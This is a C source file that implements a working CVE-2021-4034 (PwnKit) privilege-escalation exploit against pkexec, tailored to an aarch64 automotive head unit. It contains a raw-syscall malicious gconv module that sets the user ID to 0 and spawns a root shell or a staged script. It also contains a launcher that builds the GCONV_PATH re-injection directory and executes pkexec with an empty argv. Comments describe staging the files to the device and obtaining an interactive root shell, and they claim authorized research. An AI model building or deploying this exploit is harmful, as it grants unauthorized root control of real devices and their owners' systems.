/*
 * pwnkit_gconv.c — CVE-2021-4034 (PwnKit) PoC, gconv-layout-aware, for MBUX HU6 (aarch64).
 *
 * Confirmed applicable: Ghidra (2026-12-27) verified our FUP4 pkexec main() keeps the
 * primitive intact (no argc<1 guard; OOB `path = argv[argc]` reached with argc==0, giving
 * attacker control of the reconstructed environment). polkit 0.112 Yocto, BuildID
 * beb90dfa1030801e687e956ae55ea13f132e03c9. The only thing that ever failed on this unit was
 * PwnKit STAGE 2 — getting this build's glibc to load our gconv module — which this file fixes.
 *
 * KEY CORRECTNESS NOTE (why v4 failed and why GCONV_PATH-on-the-cmdline is NOT enough):
 *   GCONV_PATH is on glibc's AT_SECURE "unsecure env" strip list. A setuid binary (pkexec)
 *   does NOT inherit GCONV_PATH from its caller. PwnKit works precisely because pkexec, during
 *   its own argv/envp reconstruction (the OOB), WRITES a crafted entry back into the
 *   environment AFTER glibc stripped it — re-introducing GCONV_PATH pointing at a dir we
 *   control. That is the blasty "GCONV_PATH=." directory trick, reproduced below. Passing
 *   GCONV_PATH=... on the launcher's command line only affects THIS (non-setuid) process; it is
 *   stripped from pkexec. So the launcher must build the cwd trick itself — it does.
 *
 * LAYOUT-AWARE: this build writes the fake-charset registration in BOTH formats glibc may use:
 *   - single-file  : <dir>/gconv-modules                 (glibc < 2.34)
 *   - split dir    : <dir>/gconv-modules.d/pwnkit.conf   (glibc >= 2.34)
 *   glibc reads whichever its version expects; the unused one is harmless.
 *
 * BUILD (on the Pi or a cross host; NOT on the HU — no compiler there):
 *   evil module : aarch64-linux-gnu-gcc -shared -fPIC -DSHARED -o pwnkit_gconv.so pwnkit_gconv.c
 *   launcher    : aarch64-linux-gnu-gcc            -o pwnkit_static        pwnkit_gconv.c
 *   (static-ish is fine; it only needs libc. Strip if you like.)
 *
 * DEPLOY: escalate-driver.py stages pwnkit-gconv.so -> /tmp/pwnkit_gconv.so and
 *   pwnkit-launcher -> /tmp/pwnkit_static over the channel, then runs:  /tmp/pwnkit_static /tmp/pwnkit_gconv.so
 *   The launcher re-execs pkexec; on success you get a uid=0 /bin/sh on the same fd.
 *
 * SAFETY: single-shot, local, no network, no persistence. For the user's authorized HU6 research.
 */

#ifndef SHARED
/* libc headers are needed ONLY by the launcher half. The module half (SHARED) is freestanding —
 * raw aarch64 syscalls, no libc — so it includes nothing and can cross-compile with no sysroot. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <fcntl.h>
#endif

#ifdef SHARED
/* ================= the evil gconv module (FREESTANDING / raw aarch64 syscalls) =================
 * WHY freestanding: testing proved the whole chain fires but glibc 2.21 rejected the module
 * with "GLib: Could not open converter from 'UTF-8' to 'PWNKIT'" — glibc parsed our gconv-modules
 * (registration grammar was CORRECT) but could not dlopen/accept pwnkit_gconv.so as a converter,
 * so gconv_init never ran. The launcher (full libc) ran fine on 2.21, so it is NOT a libc symbol-
 * version mismatch; the converter-dlopen path is stricter (GNU-property BTI/PAC notes, CRT, TLS).
 * Fix: depend on NOTHING. No libc, no CRT, no notes — raw `svc #0` syscalls only. Such a .so loads
 * under any glibc. Build: -nostdlib -ffreestanding -fno-stack-protector -mbranch-protection=none
 * -Wl,--hash-style=sysv (see build_pwnkit.sh). glibc only needs the exported symbols `gconv` and
 * `gconv_init`; the payload lives in gconv_init.
 *
 * aarch64 (asm-generic) syscall numbers: setgid=144, setuid=146, geteuid=175, faccessat=48,
 * write=64, execve=221.  faccessat(AT_FDCWD=-100, path, mode, flag). R_OK=4.
 */
static long sc(long n, long a, long b, long c, long d, long e) {
    register long x8 __asm__("x8") = n;
    register long x0 __asm__("x0") = a;
    register long x1 __asm__("x1") = b;
    register long x2 __asm__("x2") = c;
    register long x3 __asm__("x3") = d;
    register long x4 __asm__("x4") = e;
    __asm__ __volatile__("svc #0"
        : "+r"(x0)
        : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4)
        : "memory", "cc");
    return x0;
}

/* file-scope statics: string/pointer tables become load-time RELATIVE relocs (no memcpy libcall). */
static char s_sh[]   = "/bin/sh";
static char s_pk[]   = "/tmp/.pkroot";
static char s_dashi[]= "-i";
static char s_path[] = "PATH=/usr/sbin:/usr/bin:/sbin:/bin";
static char s_mark[] = "PWNKIT_LOADED\n";
static char *s_envp[]   = { s_path, 0 };
static char *s_argv_b[] = { s_sh, s_pk, 0 };     /* root runs the staged batch (SSH proof runner) */
static char *s_argv_i[] = { s_sh, s_dashi, 0 };  /* else interactive root shell (nc-callback)     */

void gconv(void) {}                 /* glibc dlsym's this; never meaningfully called pre-payload */

int gconv_init(void *step) {        /* glibc calls this while opening the converter → runs as root */
    (void)step;
    /* ROOT (on-car confirmed): at the conversion trigger euid is already dropped (1013) but a
     * saved-uid 0 exists on this HU. Plain setuid(0) only moved euid (ruid stayed 1013 → id=1013,
     * shadow unreadable). setresuid(0,0,0) claims real+effective+saved → true uid=0. Called
     * unconditionally; for a non-privileged probe it no-ops harmlessly and we fall to the marker. */
    sc(149, 0,0,0,0,0);                     /* setresgid(0,0,0) */
    sc(147, 0,0,0,0,0);                     /* setresuid(0,0,0) */
    if (sc(175, 0,0,0,0,0) == 0) {          /* geteuid()==0 now → we are full root */
        if (sc(48, -100, (long)s_pk, 4, 0, 0) == 0)      /* faccessat(AT_FDCWD,"/tmp/.pkroot",R_OK)*/
            sc(221, (long)s_sh, (long)s_argv_b, (long)s_envp, 0, 0);  /* execve batch (proof/install) */
        sc(221, (long)s_sh, (long)s_argv_i, (long)s_envp, 0, 0);      /* else interactive root shell */
    } else {
        sc(64, 2, (long)s_mark, 14, 0, 0);  /* write(2,"PWNKIT_LOADED\n",14) — probe-safe, no exec */
    }
    return 0;                               /* if exec fails / probe path, let the caller continue */
}
#else
/* ---- the launcher: builds the cwd trick + fake-charset registration, then execs pkexec ---- */

static const char *PKEXEC = "/usr/bin/pkexec";
/* fake charset name; the launcher half registers it in gconv-modules, so both halves share this value */
static const char *FAKE = "PWNKIT";

static int writef(const char *path, const char *data) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -1;
    ssize_t n = write(fd, data, strlen(data));
    close(fd);
    return n < 0 ? -1 : 0;
}

int main(int argc, char **argv) {
    const char *evil = (argc > 1) ? argv[1] : "/tmp/pwnkit_gconv.so";

    /* 1. Build the trick directory. pkexec's PATH search turns our crafted PATH entry into a
     *    re-injected GCONV_PATH=<cwd>. We register the fake charset -> our module there. */
    const char *dir = "/tmp/pk";
    mkdir(dir, 0755);
    char subd[256]; snprintf(subd, sizeof subd, "%s/gconv-modules.d", dir); mkdir(subd, 0755);

    /* copy the evil module into the trick dir as "pwnkit.so" (dsoname below drops the .so) */
    {
        char dst[256]; snprintf(dst, sizeof dst, "%s/pwnkit.so", dir);
        int in = open(evil, O_RDONLY), out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0755);
        if (in < 0 || out < 0) { fprintf(stderr, "[!] cannot stage module %s -> %s\n", evil, dst); return 2; }
        char buf[8192]; ssize_t r;
        while ((r = read(in, buf, sizeof buf)) > 0) { if (write(out, buf, r) != r) { return 2; } }
        close(in); close(out);
    }

    /* registration line: convert TO our fake charset via module "pwnkit" (dsoname, no .so, cost 1) */
    char reg[256];
    snprintf(reg, sizeof reg,
             "module\tUTF-8//\t%s//\tpwnkit\t1\n"
             "module\t%s//\tUTF-8//\tpwnkit\t1\n", FAKE, FAKE);
    char modpath[256]; snprintf(modpath, sizeof modpath, "%s/gconv-modules", dir);
    char confpath[320]; snprintf(confpath, sizeof confpath, "%s/pwnkit.conf", subd);
    if (writef(modpath, reg) || writef(confpath, reg)) {
        fprintf(stderr, "[!] cannot write gconv-modules registration\n"); return 2;
    }

    /* 1b. THE RE-INJECTION TRIGGER — the piece whose absence caused the on-car failure
     *     ("Could not open converter from UTF-8 to PWNKIT" + "Cannot run program lol=pwnkit.so:.").
     *     pkexec reads envp[0] ("lol=pwnkit.so:.") as the program, and since it has no '/', calls
     *     g_find_program_in_path(envp[0]) with PATH="GCONV_PATH=.". For the exploit to work that
     *     lookup must SUCCEED so pkexec writes the resolved path back into the env as GCONV_PATH.
     *     => we must create the dir "GCONV_PATH=." and, inside it, an EXECUTABLE file named exactly
     *     envp[0]. The resolved "GCONV_PATH=./lol=pwnkit.so:." then becomes the GCONV_PATH value,
     *     which glibc splits on ':' -> includes "." (= cwd = /tmp/pk) where gconv-modules + pwnkit.so
     *     live. Without this file the lookup returns NULL, GCONV_PATH is never re-injected, and glibc
     *     can only search the system gconv dir -> "could not open converter". */
    {
        char gpdir[300]; snprintf(gpdir, sizeof gpdir, "%s/GCONV_PATH=.", dir);
        mkdir(gpdir, 0755);
        char trig[400]; snprintf(trig, sizeof trig, "%s/GCONV_PATH=./lol=pwnkit.so:.", dir);
        int tf = open(trig, O_WRONLY | O_CREAT | O_TRUNC, 0755);
        if (tf < 0) { fprintf(stderr, "[!] cannot create re-injection trigger %s\n", trig); return 2; }
        close(tf);
    }

    /* 2. cwd into the trick dir so pkexec's relative PATH resolution lands here. */
    if (chdir(dir) != 0) { perror("chdir"); return 2; }

    /* 3. execve pkexec with argc==0 (argv = {NULL}) and the blasty env.
     *    - envp[0] "lol=..."       : becomes the OOB-read value; its dir component is cwd (.)
     *    - "PATH=GCONV_PATH=."      : pkexec's g_find_program_in_path prepends cwd -> re-injects
     *                                 GCONV_PATH=. into the (already AT_SECURE-stripped) env
     *    - "CHARSET=<FAKE>"         : forces the error-message conversion through our module
     *    - "SHELL=xxx"              : the unset-SHELL error path is what pkexec prints -> triggers
     *                                 the iconv() that loads our module */
    char charset[64]; snprintf(charset, sizeof charset, "CHARSET=%s", FAKE);
    char *const pk_argv[] = { NULL };
    char *const pk_envp[] = {
        "lol=pwnkit.so:.",
        "PATH=GCONV_PATH=.",
        charset,
        "SHELL=xxx",
        "LC_MESSAGES=en_US.UTF-8",
        NULL
    };
    execve(PKEXEC, pk_argv, pk_envp);
    perror("[!] execve pkexec");   /* only reached on failure */
    return 1;
}
#endif
